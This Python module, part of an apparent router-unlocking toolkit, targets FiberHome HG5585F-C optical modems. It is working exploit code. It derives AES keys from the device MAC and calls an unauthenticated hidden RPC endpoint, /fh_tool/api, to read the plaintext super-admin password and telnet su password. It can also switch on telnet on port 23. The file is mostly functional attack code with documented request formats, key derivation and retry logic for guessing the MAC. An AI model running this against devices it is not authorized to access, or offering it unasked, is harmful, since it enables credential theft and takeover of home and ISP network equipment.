# -*- coding: utf-8 -*-
"""烽火 Pro 平台（`/fh_api` + 未认证 `/fh_tool/api`）：读取超级管理员口令。

适用：HG5585F-C（上海联通，软件 V03.00.M0000，硬件 WKE2.094.906）等较新的烽火光猫。
与 `fiberhome.py`（`telnetenable.cgi` + 工厂 CLI）、`fiberhome_cu.py`（`/cgi-bin/ajax`）
是三套不同的后端，不要混用。

2026-12 真机实测（HG5585F-C）：
  * Web 前端：`GET /fh_api/tmp/FHNCAPIS?ajaxmethod=get_refresh_sessionid`
    免认证返回 `{"sessionid": "..."}`；Web 登录走 `/fh_api/sign/DO_WEB_LOGIN`（AES 加密）。
    该接口有短时配额：连续快速请求可能返回 204/429，隔几秒恢复。
  * 隐藏 RPC：`POST /fh_tool/api`（无认证；本机在 80，电信版资料是 8080，两个都试）。
      请求/响应：Base64(AES-128-CBC-PKCS7(JSON))
      key/iv 由设备 MAC（12 位大写十六进制）派生：
          d   = sha256(MAC).hexdigest()
          key = ''.join(d[2*i+2] for i in range(16))   # 16 个 ASCII 字符
          iv  = ''.join(d[3*i+3] for i in range(16))
      payload：{"index":"1","func":"<函数名>"}（可带额外字段）
  * 可用函数：
      GetDevInfo       设备信息（model / softwareversion / hardwareversion / serialnum）
      GetAdminAccount  → {"adminname": "CUAdmin", "adminpwd": "<明文超管口令>"}
      GetTelnetInfo    → info1..info4（本机 info4 为 su 口令，info1/2/3 为空）
      TelnetEnable     → {"telnet": "1"/"0"} 开关 23 端口（写操作，默认不调用）
  * 本机 8080 未监听；`/cgi-bin/ajax`（含 web_get_brmad）均为 403，
    所以 MAC 不能从 Web 自动读，需要从背签或本机 ARP 取。

本模块默认只读。`enable_telnet=True` 时：只有 23 端口当前**未**开放才调用
TelnetEnable(1)；`restore=True` 时只把“本次开启成功的”关回 0（原本已开的不动）。
不会把原本已开的 Telnet 关掉。

依赖：`cryptography` 可选。有就用它（更快），没有就退回 `ontkit.aes`
（纯标准库实现，见 `tests/test_aes.py`）。这样仓库“标准库即可”的承诺成立，
而且缺包时 probe 不会把烽火 Pro 设备误判成“未匹配到已知框架”。
"""
import base64
import hashlib
import json
import os
import re
import socket
import subprocess
import time

from . import aes as _aes
from .core import Http, log

try:  # 可选加速路径；缺失时用纯标准库实现
    from cryptography.hazmat.primitives.ciphers import Cipher as _Cipher
    from cryptography.hazmat.primitives.ciphers import algorithms as _algorithms
    from cryptography.hazmat.primitives.ciphers import modes as _modes
    HAVE_CRYPTOGRAPHY = True
except ImportError:  # pragma: no cover - 取决于运行环境
    HAVE_CRYPTOGRAPHY = False

API_PATH = "/fh_tool/api"
SESSION_PATH = "/fh_api/tmp/FHNCAPIS"
DEFAULT_PORT = 80
DEFAULT_TELNET_PORT = 23


class RpcError(Exception):
    """fh_tool RPC 失败；reason 是机器可读短码，detail 带细节。"""

    def __init__(self, reason, detail=""):
        super(RpcError, self).__init__(detail or reason)
        self.reason = reason
        self.detail = detail or reason


def normalize_mac(mac):
    """接受 AA:BB:CC:DD:EE:FF / aa-bb-... / 12 位连写，统一成大写 12 位。"""
    hexonly = re.sub(r"[^0-9A-Fa-f]", "", mac or "")
    if len(hexonly) != 12:
        raise ValueError("MAC 需要 12 位十六进制，收到 %r" % (mac,))
    return hexonly.upper()


_MAC_RE = re.compile(r"\b([0-9A-Fa-f]{2}(?::[0-9A-Fa-f]{2}|-[0-9A-Fa-f]{2}){5})\b")


def mac_candidates(mac):
    """MAC 候选：原值、+1、-1。

    烽火机型的标签 MAC（ONU/GPON 口）与 br0（LAN 口）MAC 常差 1，
    `/fh_tool/api` 的密钥按设备内部那个 MAC 派生，给错一个就解不开。
    """
    try:
        base = normalize_mac(mac)
    except ValueError:
        return [mac]
    number = int(base, 16)
    out = [base]
    for delta in (1, -1):
        value = number + delta
        if 0 <= value <= 0xFFFFFFFFFFFF:
            out.append("%012X" % value)
    return out


def parse_neighbour_mac(text, host):
    """从邻居表（ARP / ip neigh）输出里挑出属于 host 那一行的 MAC。

    兼容 `ip neigh`（lladdr aa:bb:...）、macOS/BSD `arp -n`（at aa:bb:...）
    和 Windows `arp -a` / `ipconfig /arp`（aa-bb-cc-dd-ee-ff）。
    """
    if not text or not host:
        return ""
    # 用词边界匹配，避免把 192.168.1.1 误配到 192.168.1.10 上
    ip_re = re.compile(r"(?<![0-9.])%s(?![0-9])" % re.escape(host))
    for line in text.splitlines():
        if not ip_re.search(line):
            continue
        found = _MAC_RE.search(line)
        if found:
            return found.group(1).replace("-", ":").upper()
    return ""


def _neighbour_commands(host):
    """按平台给出读取邻居表的命令组合。"""
    if os.name == "nt":
        return [["arp", "-a", host], ["ipconfig", "/arp"]]
    return [["ip", "neigh", "show", host], ["arp", "-n", host]]


def discover_mac(host, timeout=4):
    """从本机邻居表里找 host 的 MAC；找不到返回空串。

    设备与本机同网段时可直接用它派生 `/fh_tool/api` 的 AES 密钥，
    不用再翻背签。设备在路由后面（本机不在同一网段）时找不到，属正常。
    """
    for cmd in _neighbour_commands(host):
        try:
            proc = subprocess.run(cmd, stdout=subprocess.PIPE,
                                  stderr=subprocess.DEVNULL, timeout=timeout)
        except (OSError, subprocess.SubprocessError):
            continue
        out = (proc.stdout or b"").decode("utf-8", "replace")
        mac = parse_neighbour_mac(out, host)
        if mac:
            return mac
    return ""


def derive(mac):
    """sha256(MAC) 摘要按固定步长抽 16 个十六进制字符做 key / iv（ASCII）。"""
    digest = hashlib.sha256(normalize_mac(mac).encode("ascii")).hexdigest()
    key = "".join(digest[2 * i + 2] for i in range(16)).encode("ascii")
    iv = "".join(digest[3 * i + 3] for i in range(16)).encode("ascii")
    return key, iv


def _pkcs7(raw):
    pad = 16 - (len(raw) % 16)
    return raw + bytes([pad]) * pad


def encrypt_payload(payload, key, iv, backend=None):
    """紧凑 JSON → PKCS7 → AES-128-CBC → Base64（ASCII 字符串）。"""
    raw = json.dumps(payload, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
    if backend == "aes" or (backend is None and not HAVE_CRYPTOGRAPHY):
        return base64.b64encode(_aes.cbc_encrypt(raw, key, iv)).decode("ascii")
    enc = _Cipher(_algorithms.AES(key), _modes.CBC(iv)).encryptor()
    return base64.b64encode(enc.update(_pkcs7(raw)) + enc.finalize()).decode("ascii")


def decrypt_body(body, key, iv, backend=None):
    """Base64 → AES-128-CBC → 去 PKCS7，返回 JSON 文本。"""
    data = base64.b64decode((body or "").strip().strip('"'))
    if backend == "aes" or (backend is None and not HAVE_CRYPTOGRAPHY):
        raw = _aes.cbc_decrypt(data, key, iv)
    else:
        dec = _Cipher(_algorithms.AES(key), _modes.CBC(iv)).decryptor()
        raw = dec.update(data) + dec.finalize()
        pad = raw[-1] if raw else 0
        if 1 <= pad <= 16 and raw.endswith(bytes([pad]) * pad):
            raw = raw[:-pad]
    return raw.decode("utf-8", "replace")


def parse_json(text):
    """解析 JSON；设备若带 BOM / 前后杂字，截取第一个 { 到最后一个 }。"""
    text = (text or "").strip().lstrip("\ufeff")
    if not text:
        return {}
    try:
        return json.loads(text)
    except ValueError:
        a, b = text.find("{"), text.rfind("}")
        if a >= 0 and b > a:
            try:
                return json.loads(text[a:b + 1])
            except ValueError:
                return {}
        return {}


def _net_reason(exc):
    """把网络异常归一成 reason：超时单独标出来。"""
    name = exc.__class__.__name__.lower()
    if isinstance(exc, (TimeoutError, socket.timeout)) or "timeout" in name or "timed out" in str(exc).lower():
        return "timeout"
    return "network_error"


def _port_open(host, port, timeout):
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def _wait_port_state(host, port, want_open, timeout=2.0, attempts=3, delay=0.3):
    """等端口状态收敛到 want_open，返回最后一次观测（True=开放）。"""
    state = _port_open(host, port, timeout)
    for _ in range(attempts):
        if state == want_open:
            break
        time.sleep(delay)
        state = _port_open(host, port, timeout)
    return state


class FiberHomePro:
    def __init__(self, host, port=DEFAULT_PORT, timeout=8):
        self.host, self.port, self.timeout = host, port, timeout
        base = "http://%s" % host if port in (80, None) else "http://%s:%d" % (host, port)
        self.http = Http(base, timeout)

    def rpc(self, mac, func, **params):
        """POST /fh_tool/api 一次，返回解密后的 dict。

        失败抛 RpcError，reason 取值：
          bad_mac / timeout / network_error / http_<码> / decrypt_failed /
          bad_response / rpc_result_nonzero
        """
        try:
            key, iv = derive(mac)
        except ValueError as e:
            raise RpcError("bad_mac", str(e))
        payload = {"index": "1", "func": func}
        payload.update(params)
        body = encrypt_payload(payload, key, iv)
        try:
            text, st = self.http.post(API_PATH, body, ctype="text/plain")
        except Exception as e:
            raise RpcError(_net_reason(e), "%s: %s" % (e.__class__.__name__, e))
        if st != 200:
            raise RpcError("http_%d" % st, "POST %s → HTTP %s" % (API_PATH, st))
        try:
            out = decrypt_body(text, key, iv)
        except Exception as e:
            raise RpcError("decrypt_failed", "%s: %s" % (e.__class__.__name__, e))
        data = parse_json(out)
        if not isinstance(data, dict) or not data:
            raise RpcError("bad_response", "无法解析响应：%r" % (out[:120],))
        if "result" in data and str(data.get("result")) != "0":
            raise RpcError("rpc_result_nonzero",
                           "%s → result=%r" % (func, data.get("result")))
        return data

    def get_dev_info(self, mac):
        return self.rpc(mac, "GetDevInfo")

    def get_admin_account(self, mac):
        return self.rpc(mac, "GetAdminAccount")

    def get_telnet_info(self, mac):
        return self.rpc(mac, "GetTelnetInfo")

    def set_telnet(self, mac, on):
        return self.rpc(mac, "TelnetEnable", telnet="1" if on else "0")


def probe_session_status(host, port=DEFAULT_PORT, timeout=5, retries=2, delay=0.6):
    """探测 `/fh_api/tmp/FHNCAPIS?ajaxmethod=get_refresh_sessionid`。

    返回 "hit" / "miss" / "rate_limited" / "error"。
    204 / 429 视为被限流，退避重试；重试后仍限流返回 "rate_limited"
    （不能据此判定“不是 Pro 平台”）。
    """
    base = "http://%s" % host if port in (80, None) else "http://%s:%d" % (host, port)
    attempts = max(1, int(retries) + 1)
    for i in range(attempts):
        try:
            body, st = Http(base, timeout).get(
                SESSION_PATH + "?ajaxmethod=get_refresh_sessionid")
        except Exception:
            return "error"
        if st in (204, 429):
            if i + 1 < attempts:
                time.sleep(delay * (i + 1))
                continue
            return "rate_limited"
        data = parse_json(body)
        if st == 200 and str(data.get("sessionid") or ""):
            return "hit"
        return "miss"
    return "rate_limited"


def probe_session(host, port=DEFAULT_PORT, timeout=5):
    """兼容封装：只问“是否命中”（被限流时会做一次退避重试）。"""
    return probe_session_status(host, port, timeout) == "hit"


def _apply_telnet_state(fh, out, host, mac, timeout, restore, telnet_port):
    """--enable-telnet 的状态机：只在原来关闭时开；restore 只恢复本次开启。

    结果写到 out：
      telnet_state_before / telnet_state_after  "open"/"closed"
      telnet_enable / telnet_disable             RPC 返回 dict（失败为 None）
      telnet_enable_error / telnet_disable_error 失败原因（成功为 None / 缺省）
      telnet_enable_observed_open               开完后 23 的观测
      telnet_note                                原本已开时的说明
    """
    probe_t = min(2.0, timeout)
    before = _port_open(host, telnet_port, probe_t)
    out["telnet_state_before"] = "open" if before else "closed"

    if before:
        out["telnet_note"] = "23 已开放，未调用 TelnetEnable"
        out["telnet_state_after"] = "open"
        return

    try:
        out["telnet_enable"] = fh.set_telnet(mac, True)
    except RpcError as e:
        out["telnet_enable_error"] = e.reason
        out["telnet_enable_detail"] = e.detail
        out["telnet_state_after"] = (
            "open" if _port_open(host, telnet_port, probe_t) else "closed")
        return

    opened = _wait_port_state(host, telnet_port, True, probe_t)
    out["telnet_enable_observed_open"] = opened
    out["telnet_state_after"] = "open" if opened else "closed"

    try:
        out["telnet"] = fh.get_telnet_info(mac)
    except RpcError as e:
        out["telnet_error"] = e.reason

    if not restore:
        return

    try:
        out["telnet_disable"] = fh.set_telnet(mac, False)
    except RpcError as e:
        out["telnet_disable_error"] = e.reason
        out["telnet_disable_detail"] = e.detail
        out["telnet_state_after"] = (
            "open" if _port_open(host, telnet_port, probe_t) else "closed")
        return

    still_open = _wait_port_state(host, telnet_port, False, probe_t)
    out["telnet_state_after"] = "open" if still_open else "closed"


def extract(host, mac, port=DEFAULT_PORT, timeout=8, enable_telnet=False,
            restore=True, telnet_port=DEFAULT_TELNET_PORT):
    """读设备信息 / 超管账号 / Telnet 信息，返回 dict。

    默认只读。失败时 reason 为机器可读短码（bad_mac / timeout / network_error /
    http_403 / decrypt_failed / bad_response / rpc_result_nonzero / no_admin_password）。
    detail 带人读细节。

    enable_telnet=True 时：若 23 已开放则不动；否则 TelnetEnable(1)。
    restore=True 时，仅在“本次把 23 从关闭开到开放”的情况下再 TelnetEnable(0) 恢复；
    原本就开放的设备不会被关掉。
    """
    fh = FiberHomePro(host, port, timeout)
    out = {"ok": False, "reason": "", "detail": "", "device": {}, "adminname": "",
           "adminpwd": "", "telnet": {}}
    used_mac = mac
    try:
        dev = fh.get_dev_info(mac)
    except RpcError as e:
        # 密钥派生失败多半是 MAC 不对（标签 MAC 与 br0 常差 1），换 ±1 再试。
        # MAC 不对时设备多半直接回 403（它解不开），所以 403 也要重试。
        if e.reason in ("http_403", "decrypt_failed", "bad_response"):
            for cand in mac_candidates(mac)[1:]:
                try:
                    dev = fh.get_dev_info(cand)
                except RpcError:
                    continue
                used_mac = cand
                log("INFO", "MAC %s 解不开，改用 %s 成功"
                    "（br0 与标签 MAC 常差 1）" % (mac, cand))
                break
            else:
                out["reason"], out["detail"] = e.reason, e.detail
                log("WARN", "GetDevInfo 失败：%s（%s）" % (e.reason, e.detail))
                return out
        else:
            out["reason"], out["detail"] = e.reason, e.detail
            log("WARN", "GetDevInfo 失败：%s（%s）" % (e.reason, e.detail))
            return out
    out["device"] = dev
    out["mac_used"] = used_mac

    try:
        admin = fh.get_admin_account(used_mac)
    except RpcError as e:
        out["reason"], out["detail"] = e.reason, e.detail
        log("WARN", "GetAdminAccount 失败：%s（%s）" % (e.reason, e.detail))
        return out
    out["adminname"] = str(admin.get("adminname") or "")
    out["adminpwd"] = str(admin.get("adminpwd") or "")

    try:
        out["telnet"] = fh.get_telnet_info(used_mac)
    except RpcError as e:
        out["telnet_error"] = e.reason

    if enable_telnet:
        _apply_telnet_state(fh, out, host, used_mac, timeout, restore, telnet_port)

    out["ok"] = bool(out["adminpwd"])
    if not out["ok"]:
        out["reason"] = "no_admin_password"
        out["detail"] = "GetAdminAccount 返回的 adminpwd 为空"
    return out
